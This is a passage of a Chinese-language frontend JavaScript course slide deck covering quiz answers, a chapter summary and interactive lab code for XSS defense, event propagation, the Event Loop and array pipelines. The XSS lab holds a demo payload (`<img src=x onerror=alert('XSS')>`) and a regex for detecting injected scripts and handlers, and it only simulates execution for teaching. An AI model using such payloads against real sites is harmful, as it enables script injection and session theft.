- 點擊按鈕內 `<svg>` 時，`event.target` 是 `<svg>`，`event.currentTarget` 是掛載委派監聽器的 `<ul>`，須用 `closest('button[data-action]')` 向上命中。
- 搜尋框於停止輸入後發送最後一次查詢，屬 **Debounce (防抖)**。

</div>
<div class="card">

### CCQ 6 正解：**D**

- 順序：`A`、`D`（同步）➔ `C`（Microtask `Promise`）➔ `B`（Macrotask `setTimeout`）。
- `fetch('/api/404')` 收到伺服器 HTTP 404 回應仍會 **resolve**（`res.ok === false`），故會進入 `.then()` 印出 `'OK'`。

</div>
</div>
<div class="callout">
🔍 <strong>Code Review 4 大標準重構：</strong>(1) <code>const sorted = tasks.toSorted(...)</code>；(2) <code>createElement</code> + <code>textContent</code> + <code>replaceChildren()</code>；(3) 父層事件委派 + <code>closest()</code> + <code>data-id</code>；(4) <code>async/await</code> + <code>if (!res.ok)</code> + <code>AbortSignal.timeout()</code> + <code>try/catch</code>。
</div>
</div>

<!--
本頁統整第四章後半部三題隨堂測驗 (CCQ 4 至 CCQ 6) 與 Pair Code Review 挑戰之參考解答。CCQ 4 強化防禦 DOM XSS 的安全節點建構與原子替換流程；CCQ 5 釐清事件委派中 target 與 currentTarget 的本質差異及 Debounce 選型；CCQ 6 複習 Event Loop 排程優先順序與 fetch() 對 HTTP 4xx/5xx 不自動 reject 的關鍵陷阱；底部 callout 則給出 Pair Code Review 四項反模式的標準 ES6+ 重構處方。
-->

---
<!-- header: '4.7 綜合演練、Lab 04 與解答' -->

## Ch04 核心總結與邁向 Ch05：為何需要現代前端框架？

<div class="card-deck">
<div class="two-columns">
<div class="card">

### Ch04 原生現代 JS 四大工程支柱

1. **語言與物件紀律**：預設 `const`、嚴格 `===`、`?.`/`??`、閉包、`Map`/`Set` 與 ES Modules。
2. **不可變資料流**：`map`/`filter`/`reduce`、`.toSorted()`/`.with()`、`structuredClone()`、`Object.groupBy()`。
3. **安全 DOM 與事件**：`textContent` + `replaceChildren()` 零 XSS、`O(1)` 事件委派、`AbortController` 與 Debounce。
4. **韌性非同步與儲存**：Event Loop 優先權、`Promise.all()` 並行、`res.ok` + `AbortSignal.timeout()` 與安全儲存邊界。

</div>
<div class="card">

### 🌉 銜接 Ch05：手動 `render()` 的規模痛點

當應用從 20 筆任務成長為 **50 個互動區塊**的複雜 SPA：

- 每次狀態異動都要手動呼叫 `renderList()`、`renderStats()`、`renderBadge()` ➔ **極易漏同步！**
- 整批 `replaceChildren()` 重建複雜 DOM 容易遺失輸入框焦點與捲動位置。
- **下一章 Ch05（React & Vue 3）的核心解答**：
  - **宣告式介面 `UI = f(State)`**：只需更新不可變狀態，由框架自動精準比對並修補最小差異 DOM！
  - 而框架的底層，正是本章所學的一切原生 JS 功力！

</div>
</div>
<div class="callout">
➡️ <strong>下章預告：</strong><a href="slide05t_framework.html">Ch05 現代前端框架元件化與響應式狀態管理 (React &amp; Vue 3)</a> — 看不可變資料流與事件模型如何昇華為宣告式元件架構！
</div>
</div>

<!--
本章收尾同時達成兩個教學目標：其一是將全章 56 頁內容歸納為四大可長期遷移的原生前端工程支柱；其二是為下一章 Ch05 現代前端框架建立清晰的工程動機。透過 Lab 04 親手撰寫原生 DOM 渲染與狀態同步邏輯後，學生能深刻體會「手動追蹤多個 UI 區塊更新與保持狀態一致」在系統規模擴大時的維護成本，從而真正理解 React 單向不可變狀態流與 Vue 3 細粒度響應式系統究竟解決了什麼本質問題，而非盲目背誦框架 API。
-->

<script>
(function() {
  function initWebSlides() {
    var sections = [];
    var seenTitles = new Set();
    var slideSections = document.querySelectorAll('section[id]');

    slideSections.forEach(function(sec) {
      var header = sec.querySelector('header');
      if (!header) return;
      var title = header.textContent.trim().replace(/^[◄◀]\s*/, '').replace(/\s*[►▶]$/, '').trim();
      if (!title || seenTitles.has(title)) return;
      seenTitles.add(title);
      sections.push({ id: sec.id, title: title });
    });

    if (sections.length === 0) return;

    var allTitles = sections.map(function(s) { return s.title; }).join('');
    var isEn = !/[\u4e00-\u9fa5]/.test(allTitles);
    var txtOutline = isEn ? '📑 Sections' : '📑 快速跳轉章節目錄';
    var txtCount = isEn ? (sections.length + ' sections') : ('共 ' + sections.length + ' 個章節');
    var txtTip = isEn ? 'Click to pin or hover to jump' : '點擊固定或懸停查看所有章節快速跳轉';

    function createLangSwitchBtn(secId) {
      var btn = document.createElement('a');
      btn.className = 'header-lang-switch';
      btn.textContent = isEn ? '🌐 繁' : '🌐 EN';
      btn.title = isEn ? '切換至繁體中文版 (同頁碼)' : 'Switch to English version (same slide)';
      btn.href = '#';
      btn.addEventListener('click', function(e) {
        e.preventDefault();
        e.stopPropagation();
        var loc = window.location;
        var hash = loc.hash || ('#' + (secId || '1'));
        var swapped = loc.pathname.replace(/(slide\d+)([et])(_[^/]*\.html)$/i, function(_, p1, lang, p3) {
          return p1 + (lang.toLowerCase() === 't' ? 'e' : 't') + p3;
        });
        if (swapped !== loc.pathname) {
          window.location.href = swapped + (loc.search || '') + hash;
        }
      });
      return btn;
    }

    function createDropdownWrapper(currentTitle) {
      var wrapper = document.createElement('span');
      wrapper.className = 'header-nav-wrapper';

      var titleSpan = document.createElement('span');
      titleSpan.className = 'header-nav-title';
      titleSpan.title = txtTip;
      titleSpan.appendChild(document.createTextNode(currentTitle));
      var caret = document.createElement('span');
      caret.className = 'nav-caret';
      caret.textContent = ' ▾';
      titleSpan.appendChild(caret);

      titleSpan.addEventListener('click', function(e) {
        e.stopPropagation();
        var wasOpen = wrapper.classList.contains('is-open');
        document.querySelectorAll('.header-nav-wrapper.is-open').forEach(function(w) { w.classList.remove('is-open'); });
        if (!wasOpen) wrapper.classList.add('is-open');
      });

      var dropdown = document.createElement('div');
      dropdown.className = 'nav-dropdown';
      dropdown.addEventListener('click', function(e) { e.stopPropagation(); });

      var dropHeader = document.createElement('div');
      dropHeader.className = 'nav-dropdown-header';
      var tPart = document.createElement('span');
      tPart.textContent = txtOutline;
      var cPart = document.createElement('span');
      cPart.style.fontSize = '11px';
      cPart.style.fontWeight = 'normal';
      cPart.style.color = '#64748b';
      cPart.textContent = txtCount;
      dropHeader.appendChild(tPart);
      dropHeader.appendChild(cPart);
      dropdown.appendChild(dropHeader);

      var grid = document.createElement('div');
      grid.className = 'nav-dropdown-grid';
      sections.forEach(function(s) {
        var item = document.createElement('a');
        item.className = 'nav-dropdown-item' + (s.title === currentTitle ? ' active' : '');
        item.href = '#' + s.id;
        var badge = document.createElement('span');
        badge.className = 'badge';
        badge.textContent = '#' + s.id.padStart(2, '0');
        var itemText = document.createElement('span');
        itemText.className = 'item-text';
        itemText.title = s.title;
        itemText.textContent = s.title;
        item.appendChild(badge);
        item.appendChild(itemText);
        item.addEventListener('click', function() {
          wrapper.classList.remove('is-open');
          dropdown.style.display = 'none';
          window.location.hash = '#' + s.id;
          setTimeout(function() { dropdown.style.display = ''; }, 350);
        });
        grid.appendChild(item);
      });
      dropdown.appendChild(grid);
      wrapper.appendChild(titleSpan);
      wrapper.appendChild(dropdown);
      return wrapper;
    }

    document.addEventListener('click', function(e) {
      if (!e.target.closest('.header-nav-wrapper')) {
        document.querySelectorAll('.header-nav-wrapper.is-open').forEach(function(w) { w.classList.remove('is-open'); });
      }
    });

    slideSections.forEach(function(sec) {
      var header = sec.querySelector('header');
      if (!header || header.dataset.navEnhanced) return;
      header.dataset.navEnhanced = 'true';
      var title = header.textContent.trim().replace(/^[◄◀]\s*/, '').replace(/\s*[►▶]$/, '').trim();
      if (!title) return;
      header.replaceChildren(createLangSwitchBtn(sec.id), createDropdownWrapper(title));
    });

    var secByNum = {};
    sections.forEach(function(s) {
      var m = s.title.match(/^(\d+\.\d+)\b/);
      if (m && !secByNum[m[1]]) secByNum[m[1]] = s.id;
    });
    var outlineSlide = document.querySelector('section.outline-slide, section[id="2"]');
    if (outlineSlide) {
      outlineSlide.querySelectorAll('li').forEach(function(li) {
        var link = li.querySelector(':scope > a, :scope > strong > a');
        if (link) {
          var m = link.textContent.trim().match(/^(\d+\.\d+)\b/);
          if (m && secByNum[m[1]]) link.href = '#' + secByNum[m[1]];
        }
      });
    }

    function updateZoomScale(el) {
      var sec = el.closest('section');
      if (!sec) return;
      var w = el.offsetWidth, h = el.offsetHeight;
      if (!w || !h) return;
      var x = 0, y = 0, cur = el;
      while (cur && cur !== sec && sec.contains(cur)) {
        x += cur.offsetLeft; y += cur.offsetTop; cur = cur.offsetParent;
      }
      var secW = sec.offsetWidth || 1280, secH = sec.offsetHeight || 720;
      var isLeft = el.closest(':is(.two-columns, .two-columns-64, .two-columns-73, .three-columns) > .card:first-child');
      var availW = isLeft ? (secW - 36 - x) : ((x + w) - 36);
      var availH = (y + h) - 30;
      var tag = (el.tagName || '').toLowerCase();
      var cap = (tag === 'pre' || tag === 'marp-pre') ? 1.38 : 2.0;
      var maxS = Math.max(1.0, Math.min(cap, availW / w, availH / h, (secH - 60) / h));
      el.style.setProperty('--zoom-scale', maxS.toFixed(3));
    }
    document.querySelectorAll('.card img:not(.emoji), div.content-figure img:not(.emoji), .card pre, .card marp-pre').forEach(function(el) {
      if (el.dataset.zoomBound) return;
      el.dataset.zoomBound = 'true';
      el.addEventListener('mouseenter', function() { updateZoomScale(el); });
      updateZoomScale(el);
    });

    initCh04Labs(isEn);
  }

  function initCh04Labs(isEn) {
    /* --- Lab A: DOM XSS Defense Simulator --- */
    var xssStage = document.getElementById('ch04-xss-lab');
    if (xssStage && !xssStage.dataset.labInit) {
      xssStage.dataset.labInit = 'true';
      var xssInput = xssStage.querySelector('[data-xss-input]');
      var xssBtns = xssStage.querySelectorAll('[data-payload]');
      var unsafeBadge = xssStage.querySelector('[data-xss-unsafe-badge]');
      var unsafePreview = xssStage.querySelector('[data-xss-unsafe-preview]');
      var unsafeTree = xssStage.querySelector('[data-xss-unsafe-tree]');
      var safeBadge = xssStage.querySelector('[data-xss-safe-badge]');
      var safePreview = xssStage.querySelector('[data-xss-safe-preview]');
      var safeTree = xssStage.querySelector('[data-xss-safe-tree]');

      function renderXss(val) {
        var raw = String(val == null ? '' : val);
        /* Right panel: genuine textContent + replaceChildren() */
        if (safeBadge) {
          safeBadge.textContent = isEn ? '✅ Safe TextNode Only' : '✅ Safe TextNode Only（純文字節點，零 XSS）';
        }
        if (safePreview) {
          var safeSpan = document.createElement('span');
          safeSpan.textContent = raw || (isEn ? '(empty string)' : '(空字串)');
          safePreview.replaceChildren(safeSpan);
        }
        if (safeTree) {
          safeTree.textContent = '<li>\n  └─ #text ' + JSON.stringify(raw) + (isEn ? '  ← ✅ Literal TextNode only' : '  ← ✅ 僅建立純文字節點');
        }

        /* Left panel: safe simulation of HTML parser (NEVER uses innerHTML or executes scripts) */
        var hasXss = /<\s*script\b|on[a-z]+\s*=|javascript\s*:|<\s*(iframe|svg|object|embed)\b/i.test(raw);
        var tagMatch = raw.match(/<\s*([a-z][a-z0-9]*)\b([^>]*)>([\s\S]*?)(?:<\/\s*\1\s*>)?/i);

        if (hasXss) {
          if (unsafeBadge) {
            unsafeBadge.className = 'web-lab-badge is-danger';
            unsafeBadge.textContent = isEn ? '🚨 XSS Executed! Cookie/Session at risk' : '🚨 XSS Executed! Cookie/Session 面臨外洩風險';
          }
          if (unsafePreview) {
            var frag = document.createDocumentFragment();
            if (/<\s*img\b/i.test(raw)) {
              var broken = document.createElement('span');
              broken.style.cssText = 'display:inline-block;padding:2px 7px;background:#fee2e2;color:#991b1b;border-radius:5px;font-weight:700;margin-right:6px;';
              broken.textContent = '🖼️ [Broken img]';
              frag.appendChild(broken);
            }
            var alertSpan = document.createElement('span');
            alertSpan.style.cssText = 'color:#b91c1c;font-weight:700;';
            alertSpan.textContent = isEn ? '⚡ Malicious handler triggered! Page origin compromised.' : '⚡ 惡意事件／腳本已觸發！可竊取同源 Cookie 與狀態。';
            frag.appendChild(alertSpan);
            unsafePreview.replaceChildren(frag);
          }
          if (unsafeTree) {
            var xTag = tagMatch ? tagMatch[1].toLowerCase() : 'script';
            var xAttrs = tagMatch && tagMatch[2] ? tagMatch[2].trim() : '';
            unsafeTree.textContent = '<li>\n  └─ <' + xTag + (xAttrs ? ' ' + xAttrs : '') + '>' + (isEn ? '  ← ⚠️ Script/Handler Executed!' : '  ← ⚠️ HTML Parser 解析並執行腳本!');
          }
        } else if (tagMatch) {
          var tName = tagMatch[1].toLowerCase();
          var tInner = tagMatch[3] || '';
          if (unsafeBadge) {
            unsafeBadge.className = 'web-lab-badge is-warn';
            unsafeBadge.textContent = isEn ? '⚠️ HTML Tags Parsed (Markup Injection)' : '⚠️ HTML 標籤遭解析注入（結構被竄改）';
          }
          if (unsafePreview) {
            var simEl;
            if (tName === 'b' || tName === 'strong') {
              simEl = document.createElement('strong');
            } else if (tName === 'i' || tName === 'em') {
              simEl = document.createElement('em');
            } else if (tName === 'u') {
              simEl = document.createElement('u');
            } else {
              simEl = document.createElement('span');
              simEl.style.fontWeight = '700';
              simEl.style.color = '#0f766e';
            }
            simEl.textContent = tInner || ('<' + tName + '>');
            var note = document.createElement('span');
            note.style.cssText = 'margin-left:8px;font-size:12.5px;color:#92400e;';
            note.textContent = isEn ? '(parsed as <' + tName + '> element)' : '（被解析為 <' + tName + '> 標籤）';
            unsafePreview.replaceChildren(simEl, note);
          }
          if (unsafeTree) {
            unsafeTree.textContent = '<li>\n  └─ <' + tName + '>\n       └─ #text ' + JSON.stringify(tInner);
          }
        } else {
          if (unsafeBadge) {
            unsafeBadge.className = 'web-lab-badge';
            unsafeBadge.textContent = isEn ? 'ℹ️ Plain Text (Sink Still Vulnerable)' : 'ℹ️ 純文字（無標籤，但匯入點仍具風險）';
          }
          if (unsafePreview) {
            var pSpan = document.createElement('span');
            pSpan.textContent = raw || (isEn ? '(empty string)' : '(空字串)');
            unsafePreview.replaceChildren(pSpan);
          }
          if (unsafeTree) {
            unsafeTree.textContent = '<li>\n  └─ #text ' + JSON.stringify(raw);
          }
        }
      }

      if (xssInput) {
        ['keydown', 'keyup', 'keypress', 'click', 'mousedown'].forEach(function(evtName) {
          xssInput.addEventListener(evtName, function(e) { e.stopPropagation(); });
        });
        xssInput.addEventListener('input', function() {
          xssBtns.forEach(function(b) {
            b.classList.toggle('is-active', b.dataset.payload === xssInput.value);
          });
          renderXss(xssInput.value);
        });
      }
      xssBtns.forEach(function(btn) {
        btn.addEventListener('click', function(e) {
          e.stopPropagation();
          var payload = btn.dataset.payload || '';
          if (xssInput) xssInput.value = payload;
          xssBtns.forEach(function(b) { b.classList.toggle('is-active', b === btn); });
          renderXss(payload);
        });
      });
      renderXss(xssInput ? xssInput.value : "<img src=x onerror=alert('XSS')>");
    }

    /* --- Lab B: Event Propagation & Delegation Simulator --- */
    var evStage = document.getElementById('ch04-event-lab');
    if (evStage && !evStage.dataset.labInit) {
      evStage.dataset.labInit = 'true';
      var useCapture = true;
      var stopAtTarget = false;
      var evTimers = [];

      var capBtn = evStage.querySelector('[data-ev-toggle="capture"]');
      var stopBtn = evStage.querySelector('[data-ev-toggle="stop"]');
      var resetBtn = evStage.querySelector('[data-ev-reset]');
      var logBox = evStage.querySelector('[data-ev-log]');
      var summaryBox = evStage.querySelector('[data-ev-summary]');
      var rings = {
        grandparent: evStage.querySelector('[data-ev-node="grandparent"]'),
        parent: evStage.querySelector('[data-ev-node="parent"]'),
        button: evStage.querySelector('[data-ev-node="button"]')
      };
      var childTrigger = evStage.querySelector('[data-ev-trigger="button"]');

      function clearEvTimers() {
        evTimers.forEach(function(t) { clearTimeout(t); });
        evTimers = [];
      }
      function clearRings() {
        Object.keys(rings).forEach(function(k) {
          if (rings[k]) rings[k].classList.remove('is-capture', 'is-target', 'is-bubble');
        });
      }
      function nodeLabel(k) {
        if (k === 'grandparent') return 'div#grandparent';
        if (k === 'parent') return 'section#parent';
        return 'button#child-btn';
      }
      function updateEvButtons() {
        if (capBtn) {
          capBtn.classList.toggle('is-active', useCapture);
          capBtn.textContent = (useCapture ? '✅ ' : '⬜ ') + (isEn ? 'Enable Capture Listeners (capture: true)' : '啟用 Capture 監聽 (capture: true)');
        }
        if (stopBtn) {
          stopBtn.classList.toggle('is-active', stopAtTarget);
          stopBtn.textContent = (stopAtTarget ? '🛑 ' : '⬜ ') + (isEn ? 'Call stopPropagation() at Target' : '在 Target 呼叫 stopPropagation()');
        }
      }
      function runPropagation(targetKey) {
        clearEvTimers();
        clearRings();
        var ancestors = targetKey === 'button' ? ['grandparent', 'parent'] : (targetKey === 'parent' ? ['grandparent'] : []);
        var steps = [];
        if (useCapture) {
          ancestors.forEach(function(anc) {
            steps.push({ node: anc, cls: 'is-capture', text: '[Capture] ' + nodeLabel(anc) });
          });
        }
        steps.push({
          node: targetKey,
          cls: 'is-target',
          text: '[Target]  ' + nodeLabel(targetKey) + (stopAtTarget ? '  ⛔ stopPropagation()' : '')
        });
        if (!stopAtTarget) {
          ancestors.slice().reverse().forEach(function(anc) {
            var suffix = '';
            if (anc === 'grandparent') {
              suffix = targetKey === 'button'
                ? " — closest('button') matched! ✅"
                : " — closest('button') => null";
            }
            steps.push({ node: anc, cls: 'is-bubble', text: '[Bubble]  ' + nodeLabel(anc) + suffix });
          });
        }

        var lines = [];
        if (logBox) logBox.textContent = '';
        steps.forEach(function(step, idx) {
          var timer = setTimeout(function() {
            clearRings();
            if (rings[step.node]) rings[step.node].classList.add(step.cls);
            lines.push((idx + 1) + '. ' + step.text);
            if (logBox) {
              logBox.textContent = lines.join('\n');
              logBox.scrollTop = logBox.scrollHeight;
            }
            if (idx === steps.length - 1 && summaryBox) {
              if (stopAtTarget && targetKey !== 'grandparent') {
                summaryBox.textContent = isEn
                  ? '⛔ Propagation stopped at ' + nodeLabel(targetKey) + '! Bubbling halted — div#grandparent delegated listener NEVER fired.'
                  : '⛔ 事件於 ' + nodeLabel(targetKey) + ' 呼叫 stopPropagation() 中斷！冒泡停止，div#grandparent 的事件委派監聽器完全未被觸發。';
              } else if (targetKey === 'button') {
                summaryBox.textContent = isEn
                  ? '✅ Full lifecycle complete! Event bubbled to div#grandparent where event.target.closest("button") matched #child-btn.'
                  : '✅ 完整傳播結束！事件冒泡回 div#grandparent，成功透過 event.target.closest("button") 命中 #child-btn 完成事件委派。';
              } else {
                summaryBox.textContent = isEn
                  ? 'ℹ️ Clicked ' + nodeLabel(targetKey) + '. Delegated listener checked closest("button") and safely ignored non-button clicks.'
                  : 'ℹ️ 點擊目標為 ' + nodeLabel(targetKey) + '。事件委派檢查 closest("button") 回傳 null，安全略過非按鈕點擊。';
              }
            }
          }, idx * 320);
          evTimers.push(timer);
        });
      }

      if (capBtn) {
        capBtn.addEventListener('click', function(e) {
          e.stopPropagation();
          useCapture = !useCapture;
          updateEvButtons();
        });
      }
      if (stopBtn) {
        stopBtn.addEventListener('click', function(e) {
          e.stopPropagation();
          stopAtTarget = !stopAtTarget;
          updateEvButtons();
        });
      }
      if (resetBtn) {
        resetBtn.addEventListener('click', function(e) {
          e.stopPropagation();
          clearEvTimers();
          clearRings();
          if (logBox) logBox.textContent = isEn ? '// Click any nested box on the left to trace...' : '// 點擊左側任一嵌套層級開始追蹤事件傳播...';
          if (summaryBox) summaryBox.textContent = isEn ? 'Ready. Toggle Capture or stopPropagation() above, then click #child-btn.' : '已重置。可切換上方 Capture 與 stopPropagation() 選項後點擊左側按鈕。';
        });
      }
      if (childTrigger) {
        childTrigger.addEventListener('click', function(e) {
          e.stopPropagation();
          runPropagation('button');
        });
      }
      if (rings.button) {
        rings.button.addEventListener('click', function(e) {
          e.stopPropagation();
          runPropagation('button');
        });
      }
      if (rings.parent) {
        rings.parent.addEventListener('click', function(e) {
          e.stopPropagation();
          runPropagation('parent');
        });
      }
      if (rings.grandparent) {
        rings.grandparent.addEventListener('click', function(e) {
          e.stopPropagation();
          runPropagation('grandparent');
        });
      }
      updateEvButtons();
    }

    /* --- Lab C: Event Loop Step-Through Visualizer --- */
    var elStage = document.getElementById('ch04-loop-lab');
    if (elStage && !elStage.dataset.labInit) {
      elStage.dataset.labInit = 'true';
      var stepIdx = 0;
      var autoTimer = null;

      var stepBtn = elStage.querySelector('[data-el-action="step"]');
      var autoBtn = elStage.querySelector('[data-el-action="auto"]');
      var elResetBtn = elStage.querySelector('[data-el-action="reset"]');
      var badgeEl = elStage.querySelector('[data-el-step-badge]');
      var codeLines = elStage.querySelectorAll('[data-el-line]');
      var stackBox = elStage.querySelector('[data-el-stack]');
      var microBox = elStage.querySelector('[data-el-micro]');
      var macroBox = elStage.querySelector('[data-el-macro]');
      var consoleBox = elStage.querySelector('[data-el-console]');
      var explainBox = elStage.querySelector('[data-el-explain]');

      var STEPS = [
        {
          line: 0,
          stack: ['main()'],
          micro: [],
          macro: [],
          output: [],
          tw: '準備執行全域腳本 main()。點擊「▶ 下一步」觀察 Call Stack、Microtask 與 Macrotask 的即時排程。',
          en: 'Global script main() is loaded on the Call Stack. Click "▶ Next Step" to trace Stack, Microtask, and Macrotask scheduling.'
        },
        {
          line: 1,
          stack: ['main()', "log('1: sync start')"],
          micro: [],
          macro: [],
          output: ['1: sync start'],
          tw: 'Line 1：同步 console.log() 進入 Call Stack 立即執行，印出 "1: sync start" 後彈出堆疊。',
          en: 'Line 1: Synchronous console.log() pushes onto the Call Stack, prints "1: sync start", and pops immediately.'
        },
        {
          line: 2,
          stack: ['main()', 'setTimeout(cb, 0)'],
          micro: [],
          macro: ["cb: log('2: macrotask')"],
          output: ['1: sync start'],
          tw: 'Line 2：setTimeout 交由 Web APIs 計時（0ms 到期），回呼排入 Macrotask Queue 等待，不立即執行。',
          en: 'Line 2: setTimeout delegates to Web APIs (0ms timer expires), enqueueing its callback in the Macrotask Queue.'
        },
        {
          line: 3,
          stack: ['main()', 'Promise.resolve().then(cb)'],
          micro: ["cb: log('3: microtask')"],
          macro: ["cb: log('2: macrotask')"],
          output: ['1: sync start'],
          tw: 'Line 3：已決議的 Promise.then() 將回呼排入高優先權 Microtask Queue（排程順位高於 Macrotask）。',
          en: 'Line 3: Settled Promise.then() queues its reaction callback into the high-priority Microtask Queue.'
        },
        {
          line: 4,
          stack: ['main()', "log('4: sync end')"],
          micro: ["cb: log('3: microtask')"],
          macro: ["cb: log('2: macrotask')"],
          output: ['1: sync start', '4: sync end'],
          tw: 'Line 4：主執行緒必須先跑完所有同步程式碼！印出 "4: sync end"，兩個非同步回呼仍在佇列等待。',
          en: 'Line 4: Synchronous code runs to completion first! Prints "4: sync end" while both async callbacks stay queued.'
        },
        {
          line: 5,
          stack: [],
          micro: ["cb: log('3: microtask')"],
          macro: ["cb: log('2: macrotask')"],
          output: ['1: sync start', '4: sync end'],
          tw: 'Call Stack 清空！Event Loop 規則強制「先清空整個 Microtask Queue」，即使 setTimeout(0) 更早註冊。',
          en: 'Call Stack is empty! The Event Loop MUST drain the entire Microtask Queue before taking any Macrotask.'
        },
        {
          line: 3,
          stack: ['Promise cb', "log('3: microtask')"],
          micro: [],
          macro: ["cb: log('2: macrotask')"],
          output: ['1: sync start', '4: sync end', '3: microtask'],
          tw: '執行 Microtask：取出 Promise 回呼推入 Call Stack 執行，印出 "3: microtask"，微任務佇列全數清空！',
          en: 'Microtask runs: Promise callback executes on the Call Stack, printing "3: microtask". Microtask Queue is now empty!'
        },
        {
          line: 2,
          stack: ['Timer cb', "log('2: macrotask')"],
          micro: [],
          macro: [],
          output: ['1: sync start', '4: sync end', '3: microtask', '2: macrotask'],
          tw: '執行 Macrotask：Microtask 清空後，Event Loop 才取出 setTimeout 回呼執行，印出 "2: macrotask"。',
          en: 'Macrotask runs: Only after microtasks drain does the Event Loop dequeue setTimeout, printing "2: macrotask".'
        },
        {
          line: 5,
          stack: [],
          micro: [],
          macro: [],
          output: ['1: sync start', '4: sync end', '3: microtask', '2: macrotask'],
          tw: '🏁 完成！最終輸出必為 1 ➔ 4 ➔ 3 ➔ 2。核心結論：Sync > Microtask (Promise) > Macrotask (setTimeout)。',
          en: '🏁 Complete! Guaranteed order: 1 ➔ 4 ➔ 3 ➔ 2. Priority: Sync > Microtask (Promise) > Macrotask (setTimeout).'
        }
      ];

      function renderChips(box, items, extraCls) {
        if (!box) return;
        if (!items.length) {
          var empty = document.createElement('span');
          empty.style.cssText = 'font-size:12.5px;color:#94a3b8;';
          empty.textContent = isEn ? '(empty)' : '(空)';
          box.replaceChildren(empty);
          return;
        }
        var chips = items.map(function(txt) {
          var sp = document.createElement('span');
          sp.className = 'el-chip' + (extraCls ? ' ' + extraCls : '');
          sp.textContent = txt;
          return sp;
        });
        box.replaceChildren.apply(box, chips);
      }

      function stopAuto() {
        if (autoTimer) {
          clearInterval(autoTimer);
          autoTimer = null;
        }
        if (autoBtn) {
          autoBtn.classList.remove('is-active');
          autoBtn.textContent = isEn ? '⏩ Auto Play' : '⏩ 自動播放 (Auto)';
        }
      }

      function renderStep(idx) {
        stepIdx = idx;
        var s = STEPS[idx];
        if (badgeEl) badgeEl.textContent = 'Step ' + idx + ' / ' + (STEPS.length - 1);
        codeLines.forEach(function(ln) {
          ln.classList.toggle('is-current', Number(ln.dataset.elLine) === s.line);
        });
        renderChips(stackBox, s.stack, '');
        renderChips(microBox, s.micro, 'is-micro');
        renderChips(macroBox, s.macro, 'is-macro');
        if (consoleBox) {
          consoleBox.textContent = s.output.length
            ? s.output.map(function(o) { return '> ' + o; }).join('\n')
            : (isEn ? '// (no output yet)' : '// (尚無輸出)');
        }
        if (explainBox) {
          explainBox.textContent = isEn ? s.en : s.tw;
        }
      }

      if (stepBtn) {
        stepBtn.addEventListener('click', function(e) {
          e.stopPropagation();
          stopAuto();
          renderStep(stepIdx < STEPS.length - 1 ? stepIdx + 1 : 0);
        });
      }
      if (autoBtn) {
        autoBtn.addEventListener('click', function(e) {
          e.stopPropagation();
          if (autoTimer) {
            stopAuto();
            return;
          }
          if (stepIdx >= STEPS.length - 1) renderStep(0);
          autoBtn.classList.add('is-active');
          autoBtn.textContent = isEn ? '⏸ Pause' : '⏸ 暫停播放';
          autoTimer = setInterval(function() {
            if (stepIdx < STEPS.length - 1) {
              renderStep(stepIdx + 1);
            } else {
              stopAuto();
            }
          }, 1150);
        });
      }
      if (elResetBtn) {
        elResetBtn.addEventListener('click', function(e) {
          e.stopPropagation();
          stopAuto();
          renderStep(0);
        });
      }
      renderStep(0);
    }

    /* --- Lab D: Functional Array Pipeline (filter -> map -> reduce) --- */
    var pipeStage = document.getElementById('ch04-pipe-lab');
    if (pipeStage && !pipeStage.dataset.labInit) {
      pipeStage.dataset.labInit = 'true';
      var PIPE_DATA = [
        { id: 'T1', title: 'ES6+ Scope', status: 'done', score: 90 },
        { id: 'T2', title: 'XSS Guard', status: 'todo', score: 80 },
        { id: 'T3', title: 'Delegation', status: 'done', score: 95 },
        { id: 'T4', title: 'Event Loop', status: 'todo', score: 85 }
      ];
      var pipeFilter = 'all';
      var pipeBonus = 10;
      var pipeSrc = pipeStage.querySelector('[data-pipe-src]');
      var pipeFilteredBox = pipeStage.querySelector('[data-pipe-filtered]');
      var pipeMappedBox = pipeStage.querySelector('[data-pipe-mapped]');
      var pipeCount = pipeStage.querySelector('[data-pipe-count]');
      var pipeSum = pipeStage.querySelector('[data-pipe-sum]');
      var pipeCode = pipeStage.querySelector('[data-pipe-code]');
      var fBtns = pipeStage.querySelectorAll('[data-pipe-filter]');
      var bBtns = pipeStage.querySelectorAll('[data-pipe-bonus]');

      function renderPipe() {
        if (pipeSrc) {
          pipeSrc.textContent = JSON.stringify(PIPE_DATA.map(function(x) { return x.id + ':' + x.status + '(' + x.score + ')'; }));
        }
        var filtered = PIPE_DATA.filter(function(t) { return pipeFilter === 'all' || t.status === pipeFilter; });
        var mapped = filtered.map(function(t) { return t.score + pipeBonus; });
        var total = mapped.reduce(function(acc, s) { return acc + s; }, 0);

        fBtns.forEach(function(b) { b.classList.toggle('is-active', b.dataset.pipeFilter === pipeFilter); });
        bBtns.forEach(function(b) { b.classList.toggle('is-active', Number(b.dataset.pipeBonus) === pipeBonus); });

        if (pipeFilteredBox) {
          var fChips = filtered.map(function(t) {
            var sp = document.createElement('span');
            sp.className = 'el-chip';
            sp.textContent = t.id + ' (' + t.status + ': ' + t.score + ')';
            return sp;
          });
          pipeFilteredBox.replaceChildren.apply(pipeFilteredBox, fChips);
        }
        if (pipeMappedBox) {
          var mChips = mapped.map(function(v, i) {
            var sp = document.createElement('span');
            sp.className = 'el-chip is-micro';
            sp.textContent = filtered[i].id + ' ➔ ' + v;
            return sp;
          });
          pipeMappedBox.replaceChildren.apply(pipeMappedBox, mChips);
        }
        if (pipeCount) pipeCount.textContent = (isEn ? 'Matched: ' : '命中 ') + filtered.length + (isEn ? ' items' : ' 筆');
        if (pipeSum) pipeSum.textContent = 'reduce sum = ' + total;
        if (pipeCode) {
          pipeCode.textContent =
            'const total = tasks\n' +
            '  .filter(t => ' + (pipeFilter === 'all' ? 'true' : "t.status === '" + pipeFilter + "'") + ') // -> ' + filtered.length + ' items\n' +
            '  .map(t => t.score + ' + pipeBonus + ')       // -> [' + mapped.join(', ') + ']\n' +
            '  .reduce((acc, s) => acc + s, 0); // -> ' + total;
        }
      }
      fBtns.forEach(function(btn) {
        btn.addEventListener('click', function(e) { e.stopPropagation(); pipeFilter = btn.dataset.pipeFilter; renderPipe(); });
      });
      bBtns.forEach(function(btn) {
        btn.addEventListener('click', function(e) { e.stopPropagation(); pipeBonus = Number(btn.dataset.pipeBonus); renderPipe(); });
      });
      renderPipe();
    }

    /* --- Lab E: dataset + classList + --progress Live Sync --- */
    var domStage = document.getElementById('ch04-dom-lab');
    if (domStage && !domStage.dataset.labInit) {
      domStage.dataset.labInit = 'true';
      var domStatus = 'todo';
      var domRate = 65;
      var domBtns = domStage.querySelectorAll('[data-dom-status]');
      var domSlider = document.getElementById('dom-sl-rate');
